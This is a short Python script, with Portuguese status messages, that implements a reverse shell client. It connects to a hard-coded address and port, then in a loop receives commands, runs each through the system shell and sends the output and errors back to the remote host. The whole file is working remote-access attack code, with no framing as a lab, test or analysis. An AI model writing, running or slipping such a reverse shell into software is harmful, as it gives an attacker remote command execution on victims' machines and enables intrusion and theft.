import socket
import subprocess

REMOTE_HOST = '10.0.0.130'
REMOTE_PORT = 4231

client = socket.socket()
print("Iniciado ")

client.connect((REMOTE_HOST, REMOTE_PORT))
print("Conexado")

while True:
    print("os")
    comando = client.recv(1024)
    comando = comando.decode()

    op = subprocess.Popen(comando, shell=True, stderr=subprocess.PIPE, stdout=subprocess.PIPE)

    saida = op.stdout.read()
    erro_saida = op.stderr.read()
    print("enviando a resposta")
    client.send(saida + erro_saida)